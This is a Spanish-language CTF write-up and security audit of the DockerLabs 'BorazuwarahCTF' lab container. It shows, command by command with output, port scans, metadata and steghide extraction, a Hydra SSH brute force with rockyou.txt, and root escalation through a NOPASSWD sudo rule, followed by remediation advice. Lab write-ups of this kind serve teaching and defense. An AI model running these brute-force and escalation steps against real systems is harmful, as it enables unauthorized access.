# Auditoría de Seguridad — BorazuwarahCTF (DockerLabs)

| Campo | Detalle |
|---|---|
| **Objetivo** | `172.17.0.2` (contenedor Docker, Debian GNU/Linux 12 "bookworm") |
| **Laboratorio** | DockerLabs — *BorazuwarahCTF* (dificultad: Muy Fácil) |
| **Entorno del auditor** | Kali GNU/Linux Rolling 2026.4 — `192.168.66.130` (gateway Docker: `172.17.0.1`) |
| **Fecha de ejecución** | 23/12/2026 (zona horaria `-0600`) |
| **Autor** | chifay |
| **Alcance** | Auditoría black-box de red sobre `172.17.0.2`: reconocimiento, enumeración web, análisis de imagen (esteganografía), fuerza bruta de credenciales y escalada de privilegios |
| **Resultado** | **Compromiso total:** acceso SSH como `borazuwarah` y escalada a `root` |
| **Riesgo global** | **Crítico** |

> **Autorización y ética:** las pruebas se realizaron sobre un laboratorio vulnerable desplegado localmente con fines formativos (DockerLabs), dentro de la red aislada de Docker. No se atacó ningún sistema externo.

---

## 1. Resumen ejecutivo

La máquina objetivo exponía únicamente dos servicios: **SSH** (`22/tcp`) y **HTTP** (`80/tcp`). El sitio web sólo servía una página estática con una imagen de un huevo Kinder (`imagen.jpeg`); sin embargo, esa imagen concentraba el primer eslabón de la cadena de ataque:

1. **Metadatos XMP** (`exiftool`): revelaban el nombre de usuario `borazuwarah` en el campo `Description`; el campo `Title` contenía `Password:` vacío.
2. **Esteganografía** (`steghide`): permitía extraer `secreto.txt` con **contraseña vacía**; el archivo sólo contenía una pista ("sigue buscando en la imagen!!!").
3. **Fuerza bruta SSH** (`hydra` + `rockyou.txt`): con el usuario filtrado, la contraseña `123456` (la primera entrada del diccionario) fue hallada en unos **2 segundos**.
4. **Escalada de privilegios:** el usuario pertenece al grupo `sudo` y `/etc/sudoers` contiene la regla `borazuwarah ALL=(ALL) NOPASSWD: /bin/bash`, por lo que `sudo /bin/bash` entrega una shell de `root` sin pedir contraseña.

Tiempo aproximado desde el inicio del reconocimiento hasta obtener `root`: **3 minutos**.

### Cadena de ataque

```text
[HTTP 80] http://172.17.0.2/ ──► index.html ──► imagen.jpeg
   │
   ├─ exiftool ──► XMP Description: User: borazuwarah  (Title: Password vacío)
   └─ steghide (passphrase vacía) ──► secreto.txt (pista)
                         │
                         ▼
[SSH 22] hydra + rockyou.txt ──► borazuwarah : 123456  (2 s)
                         │
                         ▼
             ssh borazuwarah@172.17.0.2  (uid=1000, grupo sudo)
                         │
                         ▼
             sudo -l ──► (ALL) NOPASSWD: /bin/bash
                         │
                         ▼
             sudo /bin/bash ──► root (uid=0)
```

### Matriz de hallazgos

| ID | Hallazgo | Severidad | Evidencia |
|---|---|---|---|
| **H-01** | Fuga de nombre de usuario válido en metadatos XMP de una imagen pública | Media | Figura 5 |
| **H-02** | Información oculta extraíble con `steghide` y contraseña vacía | Baja | Figura 6 |
| **H-03** | Credenciales SSH débiles (`borazuwarah:123456`) sin protección anti-fuerza bruta | Crítica | Figura 7 |
| **H-04** | Escalada a `root` por regla `sudoers` `NOPASSWD: /bin/bash` y pertenencia al grupo `sudo` | Crítica | Figuras 8–11 |
| **H-05** | Exposición de versiones/servicios y falta de endurecimiento perimetral | Informativa / Baja | Figuras 1–2 |

---

## 2. Reconocimiento y enumeración de puertos

Se realizó un escaneo completo de los 65 535 puertos TCP con `nmap`, seguido de detección de versiones y scripts sobre los puertos abiertos.

```bash
nmap -p- --min-rate 5000 -T4 172.17.0.2
```

Resultado: **22/tcp (ssh)** y **80/tcp (http)** abiertos; el resto cerrados.

![Figura 1. Reconocimiento de puertos con Nmap](evidencias/01-recon-nmap-puertos.png)

```bash
nmap -sCV -p22,80 172.17.0.2
```

| Puerto | Estado | Servicio | Versión |
|---|---|---|---|
| 22/tcp | open | ssh | OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0) |
| 80/tcp | open | http | Apache httpd 2.4.59 (Debian) |

![Figura 2. Detección de versiones y scripts con Nmap](evidencias/02-recon-nmap-versiones.png)

**Observaciones:** la superficie expuesta es mínima, pero SSH queda accesible desde la red del contenedor y no se observan mecanismos de filtrado perimetral.

---

## 3. Enumeración web

La raíz del servidor devuelve un HTML mínimo que incrusta una única imagen:

```bash
curl -s http://172.17.0.2/
```

```html
<html><body><img src='imagen.jpeg'></body></html>
```

![Figura 3. Reconocimiento web: index.html](evidencias/03-web-index-curl.png)

Se ejecutó fuzzing de directorios y archivos con Gobuster y el diccionario `common.txt`:

```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirb/common.txt -t 30
```

Sólo aparecen `index.html` (200) y respuestas `403` para ficheros internos de Apache (`.htaccess`, `.htpasswd`, `.hta`, `server-status`). No hay directorios ni paneles ocultos.

![Figura 4. Fuzzing de directorios con Gobuster](evidencias/04-web-fuzzing-gobuster.png)

Toda la información relevante debe provenir, por tanto, del análisis de `imagen.jpeg`.

---

## 4. Análisis de la imagen: metadatos y esteganografía

### 4.1 Descarga y metadatos (ExifTool)

![Imagen pública servida en el puerto 80 (vista original)](evidencias/00-imagen-objetivo.jpeg)

```bash
wget -q http://172.17.0.2/imagen.jpeg
exiftool imagen.jpeg
```

ExifTool muestra una imagen JPEG de 455×455 px (19 kB) con metadatos XMP insertados:

```text
XMP Toolkit                     : Image::ExifTool 12.76
Description                     : ---------- User: borazuwarah ----------
Title                           : ---------- Password:  ----------
Image Width                     : 455
Image Height                    : 455
```

El campo `Description` filtra el **nombre de usuario** `borazuwarah`; el campo `Title` deja el campo de contraseña **vacío** (no hay credencial embebida).

![Figura 5. Metadatos de la imagen con ExifTool](evidencias/05-imagen-metadatos.png)

### 4.2 Extracción esteganográfica (steghide)

Se comprobó si la imagen contenía un archivo oculto con `steghide`. Al solicitar la *passphrase* se pulsó **Enter** (contraseña vacía):

```bash
steghide extract -sf imagen.jpeg
# Enter passphrase: <vacío>
# wrote extracted data to "secreto.txt".
cat secreto.txt
```

Contenido de `secreto.txt`:

```text
Sigue buscando, aquí no está to solución
aunque te dejo una pista....
sigue buscando en la imagen!!!
```

Se trata de un señuelo/pista: el archivo oculto no contiene credenciales, pero confirma que el análisis de la imagen es la vía correcta y que el nombre de usuario obtenido en los metadatos debe utilizarse en el siguiente paso.

![Figura 6. Esteganografía con steghide y lectura de secreto.txt](evidencias/06-steghide-secreto.png)

---

## 5. Fuerza bruta de credenciales SSH

Con el usuario `borazuwarah` identificado, se lanzó un ataque de fuerza bruta contra SSH con Hydra y el diccionario `rockyou.txt` (14 344 399 contraseñas), limitando las tareas concurrentes a 4 y deteniéndose al encontrar el primer par válido:

```bash
hydra -l borazuwarah -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2 -t 4 -f
```

Resultado:

```text
[DATA] max 4 tasks per 1 server, overall 4 tasks, 14344399 login tries (l:1/p:14344399), ~3586100 tries per task
[DATA] attacking ssh://172.17.0.2:22/
[22][ssh] host: 172.17.0.2   login: borazuwarah   password: 123456
[STATUS] attack finished for 172.17.0.2 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
Hydra ... finished at 2026-12-23 09:48:35  (iniciado a las 09:48:33)
```

**Credenciales comprometidas:** `borazuwarah` : `123456`.

`123456` es la **primera contraseña** de `rockyou.txt`; el ataque se completó en unos 2 segundos. El servidor SSH no aplica bloqueo de cuenta, retraso progresivo ni límite de intentos.

![Figura 7. Fuerza bruta SSH con Hydra y rockyou.txt](evidencias/07-hydra-fuerza-bruta.png)

---

## 6. Acceso inicial por SSH

Con las credenciales obtenidas se inició sesión interactiva en el objetivo:

```bash
ssh borazuwarah@172.17.0.2
# contraseña: 123456
id
hostname
```

```text
uid=1000(borazuwarah) gid=1000(borazuwarah) groups=1000(borazuwarah),27(sudo)
5fa7d68f3410
```

El usuario pertenece al grupo **`sudo` (GID 27)**. El *banner* de Debian y el prompt confirman el acceso como el usuario comprometido en el contenedor `5fa7d68f3410`.

![Figura 8. Acceso SSH y contexto del usuario comprometido](evidencias/08-ssh-acceso.png)

---

## 7. Enumeración de privilegios y escalada a root

### 7.1 Enumeración con `sudo -l`

```bash
sudo -l
```

```text
Matching Defaults entries for borazuwarah on 5fa7d68f3410:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User borazuwarah may run the following commands on 5fa7d68f3410:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: /bin/bash
```

La salida no solicita contraseña porque existe una regla `NOPASSWD`. Se observan dos permisos:

- `(ALL : ALL) ALL`: heredado de la pertenencia al grupo `%sudo` (permitiría cualquier comando como root conociendo la contraseña del usuario).
- `(ALL) NOPASSWD: /bin/bash`: **permite ejecutar `/bin/bash` como root sin contraseña**.

![Figura 9. Enumeración de privilegios sudo (sudo -l)](evidencias/09-sudo-l.png)

### 7.2 Ejecución como root

```bash
sudo /bin/bash
whoami
id
```

```text
root@5fa7d68f3410:/home/borazuwarah# whoami
root
root@5fa7d68f3410:/home/borazuwarah# id
uid=0(root) gid=0(root) groups=0(root)
```

La escalada es directa e inmediata: no se requiere exploit, contraseña adicional ni interacción del administrador.

![Figura 10. Escalada de privilegios a root](evidencias/10-root-escalada.png)

### 7.3 Evidencia de la configuración insegura

Como `root` se revisó `/etc/sudoers` (sin comentarios ni líneas vacías):

```bash
grep -vE '^#|^$' /etc/sudoers
```

```text
Defaults        env_reset
Defaults        mail_badpass
Defaults        secure_path="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
Defaults        use_pty
root    ALL=(ALL:ALL) ALL
%sudo   ALL=(ALL:ALL) ALL
@includedir /etc/sudoers.d
borazuwarah ALL=(ALL) NOPASSWD: /bin/bash
```

La última línea es la causa raíz de la escalada trivial a `root`.

![Figura 11. Regla insegura en /etc/sudoers](evidencias/11-sudoers-config.png)

---

## 8. Hallazgos y recomendaciones

### H-01 — Fuga de nombre de usuario en metadatos XMP

- **Severidad:** Media
- **Activo afectado:** `http://172.17.0.2/imagen.jpeg` (campo XMP `dc:description`)
- **Evidencia:** Figura 5
- **Descripción:** la imagen pública incluye metadatos XMP con `User: borazuwarah`. El campo `Password:` está vacío, pero el nombre de usuario válido reduce drásticamente el espacio de búsqueda en un ataque de fuerza bruta.
- **Impacto:** enumeración de cuentas válidas y facilitación de ataques dirigidos contra SSH.
- **Recomendación:**
  - Eliminar todos los metadatos antes de publicar activos: `exiftool -all= -overwrite_original imagen.jpeg` (verificar con `exiftool`).
  - No incluir nombres de usuario internos, rutas, versiones ni notas en metadatos de archivos públicos.
  - Automatizar la limpieza de metadatos en el pipeline de publicación y usar nombres de usuario genéricos/no descriptivos.

### H-02 — Información oculta extraíble con `steghide` y contraseña vacía

- **Severidad:** Baja
- **Activo afectado:** `imagen.jpeg` → `secreto.txt`
- **Evidencia:** Figura 6
- **Descripción:** la imagen contiene un archivo embebido con `steghide` extraíble sin *passphrase*. El mensaje no entrega credenciales, pero confirma la línea de ataque y actúa como pista.
- **Impacto:** divulgación de información y refuerzo de la ingeniería social/guía del atacante. La esteganografía no debe considerarse un control de seguridad.
- **Recomendación:**
  - No ocultar información sensible (ni pistas sobre credenciales) en archivos públicos mediante esteganografía.
  - Si se usa esteganografía con fines legítimos, emplear contraseñas robustas y no reutilizar secretos; asumir que cualquier archivo publicado puede ser analizado.
  - Revisar y sanitizar los binarios antes de desplegarlos en producción.

### H-03 — Credenciales SSH débiles sin protección anti-fuerza bruta

- **Severidad:** Crítica
- **Activo afectado:** servicio SSH `172.17.0.2:22` — cuenta `borazuwarah`
- **Evidencia:** Figura 7
- **Descripción:** la contraseña `123456` (la primera de `rockyou.txt`) fue descubierta por Hydra en ~2 segundos. No hay bloqueo de cuenta, límite de intentos, retardo ni defensa automatizada visible.
- **Impacto:** acceso remoto no autorizado como usuario local; punto de entrada para escalada y movimiento lateral.
- **Recomendación:**
  - Eliminar contraseñas débiles y establecer políticas de contraseñas robustas y únicas (contrastarlas con diccionarios y bases de datos de filtraciones tipo *Have I Been Pwned*).
  - Deshabilitar autenticación por contraseña y migrar a **claves SSH** (con frase de paso), restringiendo `AllowUsers`/`AllowGroups` y `PermitRootLogin no`.
  - Desplegar mitigaciones anti-fuerza bruta: **Fail2Ban**, `MaxAuthTries`, `LoginGraceTime`, límites con `iptables`/`nftables` o un bastión/VPN.
  - Añadir autenticación multifactor (MFA) para accesos administrativos y monitoreo/alertas de intentos fallidos (p. ej., `journald`/SIEM).
  - Limitar el acceso al puerto 22 a redes de gestión.

### H-04 — Escalada de privilegios a root mediante `sudo` mal configurado

- **Severidad:** Crítica
- **Activos afectados:** `/etc/sudoers`, cuenta `borazuwarah`, grupo `sudo`
- **Evidencia:** Figuras 8, 9, 10 y 11
- **Descripción:** `borazuwarah` pertenece al grupo `sudo` (`%sudo ALL=(ALL:ALL) ALL`) y además existe la regla explícita `borazuwarah ALL=(ALL) NOPASSWD: /bin/bash`. Cualquier proceso ejecutado como ese usuario puede obtener `uid=0` con un simple `sudo /bin/bash`, sin contraseña.
- **Impacto:** escalada local completa a `root`, con control total del contenedor/sistema y persistencia.
- **Recomendación:**
  - Eliminar la regla `borazuwarah ALL=(ALL) NOPASSWD: /bin/bash` de `/etc/sudoers`.
  - Aplicar **mínimo privilegio**: autorizar sólo comandos concretos e imprescindibles, sin binarios que permitan escapar a shell (evitar `bash`, `sh`, `python`, `perl`, `vim`, `less`, `find`, `awk`, etc.).
  - Retirar al usuario del grupo `sudo` si no necesita administración; separar cuentas administrativas de cuentas de servicio.
  - Exigir contraseña para `sudo` (sin `NOPASSWD`) y valorar `Defaults timestamp_timeout=0`.
  - Auditar `/etc/sudoers` y `/etc/sudoers.d/*` con regularidad (p. ej., con `visudo -c` y herramientas de cumplimiento) y centralizar logs de `sudo`.

### H-05 — Exposición de versiones y falta de endurecimiento perimetral

- **Severidad:** Informativa / Baja
- **Activos afectados:** banners de OpenSSH y Apache, servicios expuestos en `172.17.0.2`
- **Evidencia:** Figuras 1 y 2
- **Descripción:** Nmap identifica con precisión versiones y CPE (`OpenSSH 9.2p1 Debian 2+deb12u2`, `Apache/2.4.59 (Debian)`), y el servidor web revela su cabecera `Server`. No se identificaron exploits de software necesarios para la intrusión, pero la información facilita la fase de reconocimiento.
- **Impacto:** reducción del esfuerzo del atacante para seleccionar exploits o técnicas concretas.
- **Recomendación:**
  - Reducir la verbosidad de banners cuando la política lo permita: `ServerTokens Prod`, `ServerSignature Off` en Apache; `DebianBanner no` en OpenSSH.
  - Mantener actualizados los servicios y aplicar gestión de parches/vulnerabilidades.
  - Segmentar la red y publicar únicamente los servicios estrictamente necesarios; restringir 22/80 por firewall a origen legítimo.
  - Considerar un IDS/IPS y revisión de exposición externa.

---

## 9. Conclusión

El laboratorio demuestra una cadena de compromiso completa y realista:

1. **Información pública mal sanitizada** (metadatos XMP) → usuario válido.
2. **Contraseña trivial incluida en diccionarios** (`123456`) → acceso SSH.
3. **Configuración insegura de `sudo`** (`NOPASSWD: /bin/bash`) → `root` inmediato.

Ningún paso requirió explotar una vulnerabilidad de memoria o de software: el fallo es de **configuración, exposición de información y gestión de credenciales**. La corrección prioritaria es eliminar la regla `NOPASSWD: /bin/bash`, retirar el grupo `sudo` innecesario, sustituir la contraseña débil por autenticación robusta (idealmente claves SSH/MFA) y sanitizar los metadatos de los archivos publicados.

---

## Anexo A — Comandos ejecutados

| # | Comando | Propósito | Evidencia |
|---|---|---|---|
| 1 | `nmap -p- --min-rate 5000 -T4 172.17.0.2` | Descubrimiento de puertos TCP | Figura 1 |
| 2 | `nmap -sCV -p22,80 172.17.0.2` | Detección de versiones y scripts | Figura 2 |
| 3 | `curl -s http://172.17.0.2/` | Inspección del contenido web | Figura 3 |
| 4 | `gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirb/common.txt -t 30` | Fuzzing de directorios/archivos | Figura 4 |
| 5 | `wget -q http://172.17.0.2/imagen.jpeg` | Descarga de la imagen | Figura 5 |
| 6 | `exiftool imagen.jpeg` | Análisis de metadatos XMP | Figura 5 |
| 7 | `steghide extract -sf imagen.jpeg` (passphrase vacía) | Extracción esteganográfica | Figura 6 |
| 8 | `cat secreto.txt` | Lectura del archivo extraído | Figura 6 |
| 9 | `hydra -l borazuwarah -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2 -t 4 -f` | Fuerza bruta de contraseña SSH | Figura 7 |
| 10 | `ssh borazuwarah@172.17.0.2` (`123456`) | Acceso inicial | Figura 8 |
| 11 | `id` / `hostname` | Contexto y grupos del usuario | Figura 8 |
| 12 | `sudo -l` | Enumeración de privilegios sudo | Figura 9 |
| 13 | `sudo /bin/bash` | Escalada a root | Figura 10 |
| 14 | `whoami` / `id` | Verificación de privilegios de root | Figura 10 |
| 15 | `grep -vE '^#|^$' /etc/sudoers` | Evidencia de la regla insegura | Figura 11 |

## Anexo B — Inventario de evidencias

| Archivo | Contenido |
|---|---|
| `evidencias/00-imagen-objetivo.jpeg` | Imagen pública original (`imagen.jpeg`) |
| `evidencias/01-recon-nmap-puertos.png` | Nmap: puertos 22 y 80 abiertos |
| `evidencias/02-recon-nmap-versiones.png` | Nmap: versiones OpenSSH y Apache |
| `evidencias/03-web-index-curl.png` | HTML de `index.html` |
| `evidencias/04-web-fuzzing-gobuster.png` | Resultado de Gobuster |
| `evidencias/05-imagen-metadatos.png` | Descarga y metadatos con ExifTool |
| `evidencias/06-steghide-secreto.png` | Extracción con steghide y `secreto.txt` |
| `evidencias/07-hydra-fuerza-bruta.png` | Hydra: `borazuwarah:123456` |
| `evidencias/08-ssh-acceso.png` | Acceso SSH, `id` y `hostname` |
| `evidencias/09-sudo-l.png` | Permisos `sudo -l` |
| `evidencias/10-root-escalada.png` | `sudo /bin/bash`, `whoami`, `id` (root) |
| `evidencias/11-sudoers-config.png` | `/etc/sudoers` sin comentarios |
